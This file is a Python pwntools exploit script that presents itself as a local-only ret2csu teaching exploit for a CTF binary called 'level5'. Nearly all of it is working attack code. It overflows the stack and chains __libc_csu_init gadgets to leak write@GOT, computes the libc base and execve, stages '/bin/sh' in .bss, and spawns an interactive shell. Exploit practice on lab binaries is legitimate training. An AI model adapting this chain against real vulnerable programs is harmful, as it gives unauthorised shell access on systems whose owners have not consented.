#!/usr/bin/env python3
"""
Local-only ret2csu teaching exploit for the supplied level5 ELF.
Target: ./level5
Library used for symbol offsets: ./libc.so.6

This script is intended for the supplied local CTF/course binary only.
It has not been executed or runtime-verified in this environment.
"""

import os
from pwn import *

context.arch = "amd64"
context.os = "linux"
context.log_level = "info"

HERE = os.path.dirname(os.path.abspath(__file__))
TARGET_PATH = os.path.join(HERE, "level5")
LIBC_PATH = os.path.join(HERE, "libc.so.6")

elf = ELF(TARGET_PATH, checksec=False)
libc = ELF(LIBC_PATH, checksec=False)

# Gadget locations verified against the uploaded level5 ELF disassembly.
CSU_POP = 0x40061A   # add rsp,8; pop rbx,rbp,r12,r13,r14,r15; ret
CSU_CALL = 0x400600  # move args into registers; call [r12 + rbx*8]

OFFSET_TO_SAVED_RIP = 0x80 + 8
CSU_EPILOGUE_SKIP = 0x38

def p64v(value):
    return p64(int(value))

def build_csu_call(func_ptr, arg1, arg2, arg3, return_to):
    """
    Build a ret2csu call frame for the supplied level5 binary.

    The call gadget in this binary sets:
      RDI = R15D (zero-extended to 64 bits)
      RSI = R14
      RDX = R13
    and calls qword ptr [R12 + RBX*8].

    RBX=0 and RBP=1 make the loop condition terminate after one call.
    """
    chain = flat(
        CSU_POP,
        0,                  # RBX
        1,                  # RBP
        func_ptr,           # R12: address of function-pointer slot
        arg3,               # R13 -> RDX
        arg2,               # R14 -> RSI
        arg1,               # R15D -> EDI
        CSU_CALL,
        b"C" * CSU_EPILOGUE_SKIP,
        return_to
    )
    return b"A" * OFFSET_TO_SAVED_RIP + chain

def send_csu(io, func_ptr, arg1, arg2, arg3, return_to):
    payload = build_csu_call(func_ptr, arg1, arg2, arg3, return_to)
    io.send(payload)

def main():
    # Use the supplied libc for symbol offsets and preload it for this local
    # process. A compatible dynamic loader may still be required by the host.
    env = os.environ.copy()
    env["LD_PRELOAD"] = LIBC_PATH
    io = process(TARGET_PATH, env=env)

    write_got = elf.got["write"]
    read_got = elf.got["read"]
    main_addr = elf.symbols["main"]
    bss_addr = elf.bss()

    # Stage 1: call write(1, write@GOT, 8) to disclose the resolved write address.
    io.recvuntil(b"Hello, World\n")
    send_csu(
        io,
        func_ptr=write_got,
        arg1=1,
        arg2=write_got,
        arg3=8,
        return_to=main_addr
    )

    leaked_write = u64(io.recvn(8))
    libc_base = leaked_write - libc.symbols["write"]
    execve_addr = libc_base + libc.symbols["execve"]

    log.success("write leak: " + hex(leaked_write))
    log.success("calculated libc base: " + hex(libc_base))
    log.success("execve address: " + hex(execve_addr))

    # Stage 2: place the resolved execve pointer and a path string in .bss.
    io.recvuntil(b"Hello, World\n")
    send_csu(
        io,
        func_ptr=read_got,
        arg1=0,
        arg2=bss_addr,
        arg3=16,
        return_to=main_addr
    )
    io.send(p64v(execve_addr) + b"/bin/sh\x00")

    # Stage 3: indirect call through the pointer stored at .bss.
    # RDI points to the path at .bss+8; RSI and RDX are NULL.
    io.recvuntil(b"Hello, World\n")
    send_csu(
        io,
        func_ptr=bss_addr,
        arg1=bss_addr + 8,
        arg2=0,
        arg3=0,
        return_to=main_addr
    )

    io.interactive()

if __name__ == "__main__":
    main()
